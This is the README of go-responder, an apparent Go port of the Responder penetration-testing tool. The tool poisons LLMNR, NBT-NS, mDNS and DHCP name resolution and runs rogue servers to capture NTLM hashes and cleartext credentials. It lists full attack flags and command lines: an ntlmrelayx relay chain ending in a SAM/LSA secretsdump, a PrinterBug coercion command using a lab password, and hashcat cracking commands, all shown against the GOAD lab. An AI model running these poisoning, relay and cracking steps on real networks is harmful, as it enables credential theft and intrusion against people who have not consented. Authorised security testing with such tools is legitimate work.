# go-responder

A zero-dependency, single static binary port of [Responder](https://github.com/lgandx/Responder) written in Go.  
Captures NTLMv1/NTLMv2 hashes and cleartext credentials from LLMNR, NBT-NS, mDNS poisoning and rogue protocol servers.

```
  ██████╗  ██████╗       ██████╗ ███████╗███████╗██████╗  ██████╗ ███╗   ██╗██████╗ ███████╗██████╗
 ██╔════╝ ██╔═══██╗      ██╔══██╗██╔════╝██╔════╝██╔══██╗██╔═══██╗████╗  ██║██╔══██╗██╔════╝██╔══██╗
 ██║  ███╗██║   ██║█████╗██████╔╝█████╗  ███████╗██████╔╝██║   ██║██╔██╗ ██║██║  ██║█████╗  ██████╔╝
 ██║   ██║██║   ██║╚════╝██╔══██╗██╔══╝  ╚════██║██╔═══╝ ██║   ██║██║╚██╗██║██║  ██║██╔══╝  ██╔══██╗
 ╚██████╔╝╚██████╔╝      ██║  ██║███████╗███████║██║     ╚██████╔╝██║ ╚████║██████╔╝███████╗██║  ██║
  ╚═════╝  ╚═════╝       ╚═╝  ╚═╝╚══════╝╚══════╝╚═╝      ╚═════╝ ╚═╝  ╚═══╝╚═════╝ ╚══════╝╚═╝  ╚═╝
```

## Features

### Poisoners
| Protocol | Port | Description |
|----------|------|-------------|
| LLMNR | UDP 5355 | Link-Local Multicast Name Resolution |
| NBT-NS | UDP 137 | NetBIOS Name Service |
| mDNS | UDP 5353 | Multicast DNS |
| DNS | TCP/UDP 53 | Rogue DNS server |
| DHCPv6 + Router Advertisement | UDP 547 / ICMPv6 | mitm6-style IPv6 takeover - advertises us as the IPv6 DNS server (`-6`) |
| Rogue DHCPv4 | UDP 67/68 | Hands out our IP as DNS/gateway to new DHCP clients (`-dhcp`, off by default - disruptive) |

### Capture Servers
| Protocol | Port | Captures |
|----------|------|---------|
| SMB | 445 | NTLMv1/v2 (SMB1 + SMB2) |
| HTTP | 80 | NTLMv2, Basic auth cleartext |
| HTTPS | 443 | NTLMv2 (self-signed cert) |
| FTP | 21 | NTLMv2, cleartext |
| SMTP | 25 | NTLMv2, inline token, or `AUTH LOGIN`/`PLAIN` cleartext (`-smtp-auth` to restrict which mechanisms are advertised) |
| POP3 | 110 | NTLMv2, cleartext USER/PASS |
| IMAP | 143 | NTLMv2, cleartext LOGIN |
| LDAP | 389 | NTLMv2 SASL, cleartext simple bind |
| LDAPS | 636 | Same as LDAP, over TLS (self-signed cert) |
| MSSQL | 1433 | NTLMv2 SSPI |
| DCE-RPC | random | NTLMv2 BIND/AUTH3 |
| WinRM | 5985 | NTLMv2 |
| HTTP Proxy | 3128 | NTLMv2, Basic auth cleartext |
| Kerberos | 88 | AS-REQ pre-auth capture, or `-kerberos-force-ntlm` to force NTLM fallback instead |
| SNMP | 161 | v1/v2c community strings, v3 USM auth (hashcat `-m 25000` family) |
| MQTT | 1883 | CONNECT username/password (cleartext) |
| RDP | 3389 | NTLMv1/v2 over CredSSP/NLA |

### Recon (passive)
- **NetBIOS Browser sniffer** (UDP 138) - fingerprints Domain Controller / Local Master Browser / Browser Election announcements on the wire. Logged in `-A`/`-v` mode. (Does not implement upstream's SMB-mailslot RAP `NetServerEnum3` active domain enumeration.)

### Additional
- WPAD PAC file serving (auto-proxy poisoning)
- Trigger file generation - SCF, URL, LNK, desktop.ini (for writable share attacks)
- IP and hostname allow/deny filtering (`-RespondTo`, `-DontRespondTo`, `-RespondToName`, `-DontRespondToName`) - supports exact IPs, CIDR (`10.0.0.0/24`) and ranges (`10.20.1.100-150`), IPv6 included
- `DontRespondToTLD` (mDNS) - never answers `_dosvc` (Windows Delivery Optimization) by default
- NTLMv1 downgrade (`-lm`) for hashcat `-m 5500`
- Fixed or random NTLM challenge (`-c`)
- Analyze mode - log queries, never poison (`-A`)
- Selective poisoning — skip signing-required hosts (`--selective`)
- **Persistent credential DB** — JSON file tracks captured accounts across runs; already-known accounts are flagged `✓ KNOWN` instead of re-captured
- **Rich capture output** — protocol-coloured cards show account, version, hashcat mode and hash at a glance
- **ntlmrelayx compatible** — run with `-no-smb` to hand port 445 to ntlmrelayx for relay attacks
- **Responder.conf-style config file** (`-config path/to/Responder.conf`) - reuses upstream's `[Responder Core]`/`[Kerberos]` INI keys (`RespondTo`, `DontRespondTo`, `DontRespondToTLD`, `Challenge`, `KerberosMode`, `AutoIgnoreAfterSuccess`, `CaptureMultipleCredentials`, `CaptureMultipleHashFromSameHost`); CLI flags always override it
- `AutoIgnoreAfterSuccess` / `CaptureMultipleCredentials` / `CaptureMultipleHashFromSameHost` toggles (set via config file)
- **Device-under-test hostname** — captures the client's NTLM Workstation name (visible in a packet capture, but otherwise easy to miss) and shows it as a `Host` line in the capture card, across every protocol that authenticates via NTLM
- **`SSLKEYLOGFILE`** — set the env var to log TLS session secrets for HTTPS/LDAPS/RDP, so captured sessions can be decrypted and inspected in Wireshark
- **Per-connection NTLM challenge** — unless `-c` fixes one, a fresh random challenge is generated for every connection (not one value reused for the whole run), matching upstream's default and avoiding precomputation/correlation across captures from the same engagement

## Feature parity with upstream Responder

Implemented: all poisoners/servers upstream ships except where noted below. Deliberately different or not ported:

| Upstream feature | Status |
|---|---|
| MultiRelay.py (built-in NTLM relay) | Not re-implemented by design - pair with impacket's `ntlmrelayx.py` instead (`-no-smb`); see "Pairing with ntlmrelayx" below |
| QUIC/HTTP3 server (`servers/QUIC.py`) | Not implemented |
| RunFinger.py / Icmp-Redirect.py / DNSUpdate.py / FindSQLSrv.py (standalone recon tools) | Not ported - see [docs/UPSTREAM-ISSUES.md](docs/UPSTREAM-ISSUES.md) |
| Browser.py's RAP `NetServerEnum3` active SMB domain enumeration | Not ported - passive NBT datagram fingerprinting only (see above) |
| HTTP server `Serve-Exe`/`Serve-Html`/custom WPAD script/`HTMLToInject` (serving a payload EXE or injecting HTML into proxied pages) | Not ported |
| MySQL (`MYSQL = On` in Responder.conf) | Not applicable - upstream itself has no MySQL server either, only a config toggle and a DNS SRV record |
| DHCP poisoning strategy | Different implementation: upstream races the legitimate DHCP server with a spoofed-source-IP forged ACK (raw `AF_PACKET`/IP header injection); go-responder answers directly as its own rogue DHCP server (simpler, portable, no raw sockets) |

## Installation

### Pre-built binaries

```
release/go-responder-linux-amd64       # ELF static, no deps
release/go-responder-windows-amd64.exe # PE static, no deps
```

### Build from source

Requires Go 1.21+.

```
make linux    # build Linux ELF  → release/go-responder-linux-amd64
make windows  # build Windows PE → release/go-responder-windows-amd64.exe
make all      # both
```

## Usage

```
sudo ./go-responder-linux-amd64 -i eth0
```

### Flags

```
Core:
  -i <iface>        Network interface (required)
  -v                Verbose output
  -o <file>         Output file for captured hashes (default: hashes.txt)
  -db <file>        Persistent credential DB (default: hashes.db)
  -c <hex>          Fixed 8-byte NTLM challenge (random if not set)
  -A                Analyze mode - log queries but do not poison
  -lm               Force NTLMv1 downgrade (removes EXTENDED_SESSIONSECURITY)
  -config <file>    Load a Responder.conf-style config file (CLI flags override it)

Disable servers:
  -no-smb           Disable SMB server
  -no-http          Disable HTTP server
  -no-https         Disable HTTPS server
  -no-ftp           Disable FTP server
  -no-smtp          Disable SMTP server
  -no-pop3          Disable POP3 server
  -no-imap          Disable IMAP server
  -no-ldap          Disable LDAP server
  -no-dns           Disable DNS server
  -no-dcerpc        Disable DCE-RPC server
  -no-mssql         Disable MSSQL server
  -no-winrm         Disable WinRM server
  -no-kerberos      Disable Kerberos server
  -no-proxy         Disable HTTP proxy
  -no-snmp          Disable SNMP server
  -no-mqtt          Disable MQTT server
  -no-rdp           Disable RDP server
  -no-browser       Disable NetBIOS Browser datagram sniffer
  -no-ldaps         Disable LDAPS (LDAP over TLS, port 636) server

IPv6 / DHCP:
  -6                Enable mitm6-style DHCPv6+RA IPv6 takeover (advertise us as IPv6 DNS)
  -dhcp             Enable rogue DHCPv4 poisoning (disruptive, off by default)
  -dhcp-primary-dns <ip>    Primary DNS to hand out via rogue DHCP (default: our IP)
  -dhcp-secondary-dns <ip>  Secondary DNS to hand out via rogue DHCP
  -dhcp-router <ip>         Router/gateway to hand out via rogue DHCP (default: our IP)

Kerberos:
  -kerberos-force-ntlm      Answer AS-REQ with KDC_ERR_ETYPE_NOSUPP to force NTLM fallback

SMTP:
  -smtp-auth <list>         Comma-separated AUTH mechanisms to advertise: ntlm,login,plain
                            (default: all three; e.g. -smtp-auth login,plain drops NTLM to test downgrade)

Relay:
  -selective        Selective poisoning: only target hosts where SMB signing is not required

WPAD:
  -wpad             Enable WPAD PAC file serving
  -wpad-proxy <host:port>   Proxy to advertise in PAC file (default: self:3128)

Filtering:
  -RespondTo/-R <ip,...>          Only respond to these IPs/CIDRs/ranges
  -DontRespondTo/-r <ip,...>      Never respond to these IPs/CIDRs/ranges
  -RespondToName/-T <host,...>    Only respond to these hostnames
  -DontRespondToName/-N <host,...> Never respond to these hostnames

Trigger files:
  -lnkgen <dir>     Generate SCF/URL/LNK/desktop.ini trigger files and exit
```

### Examples

```
# Full capture on eth0
sudo ./go-responder-linux-amd64 -i eth0 -v

# Analyze mode - see who is querying without poisoning
sudo ./go-responder-linux-amd64 -i eth0 -A -v

# Force NTLMv1 (hashcat -m 5500)
sudo ./go-responder-linux-amd64 -i eth0 -lm

# Target a specific subnet, exclude a machine
sudo ./go-responder-linux-amd64 -i eth0 -R 10.10.10.0/24 -r 10.10.10.1

# Generate UNC trigger files for writable share attack
sudo ./go-responder-linux-amd64 -i eth0 -lnkgen /tmp/triggers

# SMB only (disable everything else)
sudo ./go-responder-linux-amd64 -i eth0 -no-http -no-https -no-ftp -no-smtp -no-pop3 -no-imap -no-ldap -no-dcerpc -no-mssql -no-winrm -no-kerberos -no-proxy

# Pair with ntlmrelayx for relay attacks (go-responder poisons, ntlmrelayx relays)
sudo ./go-responder-linux-amd64 -i eth0 -no-smb    # Terminal 1 — poison all protocols except SMB
sudo ntlmrelayx.py -tf targets.txt -smb2support     # Terminal 2 — ntlmrelayx owns port 445

# Resume a session — accounts already in hashes.db will show as KNOWN
sudo ./go-responder-linux-amd64 -i eth0 -db hashes.db -o hashes.txt
```

### Pairing with ntlmrelayx

go-responder handles poisoning and capture. For relay attacks, pair it with `ntlmrelayx.py` from impacket: run go-responder with `-no-smb` so ntlmrelayx can own port 445.

```
# Terminal 1 — go-responder poisons LLMNR/NBT-NS/mDNS, captures everything else
sudo ./go-responder-linux-amd64 -i eth0 -no-smb -v

# Terminal 2 — ntlmrelayx relays incoming SMB auth to targets
sudo ntlmrelayx.py -tf targets.txt -smb2support
```

#### End-to-end example: validated against GOAD-Light

The complete chain: LLMNR/NBT-NS/mDNS poisoning, relayed to a member server where SMB signing is not required, ending in a full SAM/LSA dump.

```bash
# go-responder: poison the segment, hand ports 445/80 to the relay (poisoners stay up)
sudo ./release/go-responder-linux-amd64 -i vboxnet0 -v -no-smb -no-http

# ntlmrelayx: relay to the signing-disabled member server, keep the sessions
ntlmrelayx.py -t smb://192.168.56.22 -smb2support -socks
```

**1. go-responder poisons the LLMNR / NBT-NS / mDNS name lookups on the segment:**

![go-responder poisoning LLMNR, NBT-NS and mDNS](docs/img/go-responder-poisoning.png)

**2. a poisoned domain-admin authentication is relayed to CASTELBLACK (`signing:False`) and held as a live SOCKS session (AdminStatus TRUE):**

![ntlmrelayx holding the relayed domain-admin SOCKS session](docs/img/ntlmrelayx-socks-admin.png)

**3. secretsdump through the relayed session pulls CASTELBLACK's SAM, cached domain credentials, and LSA secrets:**

![secretsdump of CASTELBLACK through the relayed session](docs/img/relay-secretsdump-castelblack.png)

### Testing against GOAD (Game of Active Directory)

GOAD lab: `vboxnet6`, attacker IP `192.168.62.1`, WINTERFELL DC `192.168.62.11`.

```
sudo ./go-responder-linux-amd64 -i vboxnet6 -v -o /tmp/hashes.txt -db /tmp/hashes.db
```

Coerce `WINTERFELL$` to authenticate via PrinterBug:

```
nxc smb 192.168.62.11 \
    -d north.sevenkingdoms.local \
    -u eddard.stark \
    -p 'FightP3aceAndHonor!' \
    -M coerce_plus \
    -o LISTENER=192.168.62.1 METHOD=Printerbug
```

Run the coerce command a second time to see `✓ KNOWN` (dedup in action).

### Capture output

Each credential captured is rendered as a colour-coded card:

```
────  [SMB]  ★ NEW    NTLMv2  192.168.62.11:52341
   Account  NORTH\WINTERFELL$
   Hashcat  -m 5600 hashes.txt
   Hash     WINTERFELL$::NORTH:aabb...:ccdd...:eeff...
────────────────────────────────────────────────────────────────
```

If the same account (`domain\username`) was captured in a previous run the card shows `✓ KNOWN` and the hash is not written to the text file again.  The persistent DB (default `hashes.db`) survives between runs; delete it to start fresh.

### Hash output format

NTLMv2 (hashcat `-m 5600`):
```
USER::DOMAIN:CHALLENGE:NTProofStr:blob
```

NTLMv1 with `-lm` (hashcat `-m 5500`):
```
USER::DOMAIN:LMResponse:NTResponse:CHALLENGE
```

Kerberos PA-ENC-TIMESTAMP (hashcat `-m 7500`, RC4-HMAC etype 23):
```
$krb5pa$23$USER$REALM$hex-ciphertext
```

## Testing

```
bash test.sh
```

Runs 375+ unit tests covering all handler/parser functions (`internal/server` ~82%, `internal/poisoner` ~62%, `internal/core` ~53%, `internal/db` ~72% statement coverage).  
The untested remainder is mostly `serve*`/`poison*` infinite-loop listeners that require root and live network interfaces or raw sockets (tested instead via their exported `Handle*`/`Build*`/`Parse*` functions, which cover the actual protocol logic).

## Cracking captured hashes

```
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt    # NTLMv2
hashcat -m 5500 hashes.txt /usr/share/wordlists/rockyou.txt    # NTLMv1
```

## Contributing

See [CONTRIBUTING.md](CONTRIBUTING.md) for the PR checklist (build/vet/test requirements,
how to verify a protocol-fix claim, and red flags reviewers should watch for).

## Upstream issue triage

[docs/UPSTREAM-ISSUES.md](docs/UPSTREAM-ISSUES.md) tracks which of upstream Responder's
GitHub issues are structurally fixed by the Go rewrite, which still apply here, and which
are out of scope.

## Credits

Based on [Responder](https://github.com/lgandx/Responder) by Laurent Gaffie (lgandx).  
Go port - zero Python, zero dependencies, single static binary for air-gapped environments.
